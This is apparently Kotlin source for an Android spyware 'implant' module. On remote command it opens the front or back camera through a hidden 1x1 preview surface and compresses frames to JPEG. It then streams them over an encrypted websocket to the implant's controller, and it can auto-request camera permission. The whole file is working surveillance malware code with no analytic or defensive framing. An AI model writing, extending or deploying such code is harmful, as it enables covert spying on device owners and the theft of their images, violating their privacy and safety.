package com.platform.agent.modules

import android.content.Context
import android.content.pm.ServiceInfo
import android.graphics.Bitmap
import android.graphics.Matrix
import android.graphics.SurfaceTexture
import android.view.Surface
import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageAnalysis
import androidx.camera.core.ImageProxy
import androidx.camera.core.Preview
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.core.content.ContextCompat
import androidx.lifecycle.Lifecycle
import androidx.lifecycle.LifecycleOwner
import androidx.lifecycle.LifecycleRegistry
import com.platform.agent.PlatformApplication
import com.platform.agent.core.Clock
import com.platform.agent.core.Logx
import com.platform.agent.net.WsClient
import com.platform.agent.service.ImplantService
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.util.concurrent.CountDownLatch
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicLong

object CameraStreamModule : ImplantModule {
    override val commandName = "camera_stream"

    private val active = AtomicBoolean(false)
    private val lastFrameTimeMs = AtomicLong(0L)
    private val analysisExecutor = Executors.newSingleThreadExecutor()
    @Volatile private var providerRef: ProcessCameraProvider? = null
    @Volatile private var streamLifecycle: StreamLifecycleOwner? = null
    private val streamHoldsLock = AtomicBoolean(false)

    override fun execute(context: Context, params: JSONObject): JSONObject {

        ModulePermissions.requireCamera(context, autoPrompt = params.optBoolean("auto_prompt_permission", true)) {
            try { execute(context, params) } catch (_: Exception) {}
        }?.let { return it }
        val start = params.optBoolean("start", true)
        val facingParam = params.optString("facing", "back").lowercase()
        val intervalMs = params.optLong("interval_ms", 500L).coerceIn(150L, 5000L)
        return if (start) startStream(context, facingParam, intervalMs) else stopStream()
    }

    fun forceStopForCapture() {
        if (!active.get() && !streamHoldsLock.get()) return
        Logx.w("CameraStreamModule", "forceStopForCapture")
        stopStreamInternal(waitUnbind = true)
    }

    private fun startStream(context: Context, facing: String, intervalMs: Long): JSONObject {
        if (active.get()) {
            stopStreamInternal(waitUnbind = true)
            try { Thread.sleep(250) } catch (_: InterruptedException) {}
        }
        val ws = WsClient.current()
        if (ws == null || !ws.isConnected()) {
            return JSONObject().put("ok", false).put("streaming", false).put("error", "websocket_not_connected")
        }
        if (!CameraLock.tryAcquire("stream", 2500L)) {
            return JSONObject()
                .put("ok", false)
                .put("streaming", false)
                .put("error", "camera_busy")
                .put("holder", CameraLock.currentHolder() ?: "unknown")
                .put("hint", "Another camera operation is in progress. Retry in a moment.")
        }
        streamHoldsLock.set(true)
        if (!active.compareAndSet(false, true)) {
            streamHoldsLock.set(false)
            CameraLock.release("stream")
            return JSONObject().put("ok", true).put("streaming", true).put("status", "already_running")
        }
        ImplantService.instance?.upgradeFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)

        val bindLatch = CountDownLatch(1)
        val bindError = AtomicBoolean(false)
        val mainExecutor = ContextCompat.getMainExecutor(context)
        mainExecutor.execute {
            try {
                val future = ProcessCameraProvider.getInstance(context)
                future.addListener({
                    try {
                        val provider = future.get()
                        providerRef = provider
                        val lifecycleOwner = StreamLifecycleOwner().also {
                            it.markResumed()
                            streamLifecycle = it
                        }
                        val selector = if (facing == "front") {
                            CameraSelector.DEFAULT_FRONT_CAMERA
                        } else {
                            CameraSelector.DEFAULT_BACK_CAMERA
                        }

                        // Tiny Preview surface — some OEM HALs need a preview
                        // stream bound or ImageAnalysis frames stop being delivered.
                        val preview = Preview.Builder().build().also { pv ->
                            pv.setSurfaceProvider { request ->
                                val st = SurfaceTexture(0).apply { setDefaultBufferSize(1, 1) }
                                val surface = Surface(st)
                                request.provideSurface(surface, mainExecutor) {
                                    try { surface.release() } catch (_: Exception) {}
                                    try { st.release() } catch (_: Exception) {}
                                }
                            }
                        }

                        val analyzer = ImageAnalysis.Builder()
                            .setBackpressureStrategy(ImageAnalysis.STRATEGY_KEEP_ONLY_LATEST)
                            .build()
                            .also { analysis ->
                                analysis.setAnalyzer(analysisExecutor) { imageProxy ->
                                    processFrame(imageProxy, intervalMs)
                                }
                            }
                        provider.unbindAll()
                        provider.bindToLifecycle(lifecycleOwner, selector, preview, analyzer)
                    } catch (ex: Exception) {
                        Logx.e("CameraStreamModule", "Failed to bind CameraX stream", ex)
                        bindError.set(true)
                        active.set(false)
                        if (streamHoldsLock.compareAndSet(true, false)) {
                            CameraLock.release("stream")
                        }
                        ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
                    } finally {
                        bindLatch.countDown()
                    }
                }, mainExecutor)
            } catch (ex: Exception) {
                Logx.e("CameraStreamModule", "Camera provider lookup error", ex)
                bindError.set(true)
                active.set(false)
                if (streamHoldsLock.compareAndSet(true, false)) {
                    CameraLock.release("stream")
                }
                ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
                bindLatch.countDown()
            }
        }

        bindLatch.await(8, TimeUnit.SECONDS)
        if (bindError.get() || !active.get()) {
            return JSONObject()
                .put("ok", false)
                .put("streaming", false)
                .put("error", "camera_bind_failed")
        }

        return JSONObject()
            .put("ok", true)
            .put("streaming", true)
            .put("facing", facing)
            .put("interval_ms", intervalMs)
    }

    private fun stopStream(): JSONObject {
        stopStreamInternal(waitUnbind = false)
        return JSONObject().put("ok", true).put("streaming", false)
    }

    private fun stopStreamInternal(waitUnbind: Boolean) {
        active.set(false)
        val latch = if (waitUnbind) CountDownLatch(1) else null
        try {
            ContextCompat.getMainExecutor(PlatformApplication.appContext).execute {
                try {
                    providerRef?.unbindAll()
                    streamLifecycle?.markDestroyed()
                } catch (_: Exception) {
                } finally {
                    providerRef = null
                    streamLifecycle = null
                    if (streamHoldsLock.compareAndSet(true, false)) {
                        CameraLock.release("stream")
                    }
                    latch?.countDown()
                }
            }
        } catch (_: Exception) {
            if (streamHoldsLock.compareAndSet(true, false)) {
                CameraLock.release("stream")
            }
            latch?.countDown()
        }
        if (latch != null) {
            try {
                latch.await(2, TimeUnit.SECONDS)
            } catch (_: InterruptedException) {
                Thread.currentThread().interrupt()
            }
        }
        if (streamHoldsLock.compareAndSet(true, false)) {
            CameraLock.release("stream")
        }
        ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
    }

    private fun processFrame(imageProxy: ImageProxy, minIntervalMs: Long) {
        try {
            if (!active.get()) return
            val now = Clock.monotonicMillis()
            val prev = lastFrameTimeMs.get()
            if (now - prev < minIntervalMs) return
            if (!lastFrameTimeMs.compareAndSet(prev, now)) return
            val rawBitmap = imageProxy.toBitmap()
            val rotation = imageProxy.imageInfo.rotationDegrees
            val finalBitmap = if (rotation != 0) {
                val matrix = Matrix().apply { postRotate(rotation.toFloat()) }
                Bitmap.createBitmap(rawBitmap, 0, 0, rawBitmap.width, rawBitmap.height, matrix, true).also {
                    rawBitmap.recycle()
                }
            } else rawBitmap
            val out = ByteArrayOutputStream()
            finalBitmap.compress(Bitmap.CompressFormat.JPEG, 70, out)
            finalBitmap.recycle()
            WsClient.current()?.sendEncryptedEvent("camera_frame", out.toByteArray(), "image/jpeg")
        } catch (ex: Exception) {
            Logx.d("CameraStreamModule", "Frame encode error: ${ex.message}")
        } finally {
            try { imageProxy.close() } catch (_: Exception) {}
        }
    }

    private class StreamLifecycleOwner : LifecycleOwner {
        private val registry = LifecycleRegistry(this)
        override val lifecycle: Lifecycle get() = registry
        fun markResumed() { registry.currentState = Lifecycle.State.RESUMED }
        fun markDestroyed() { registry.currentState = Lifecycle.State.DESTROYED }
    }
}
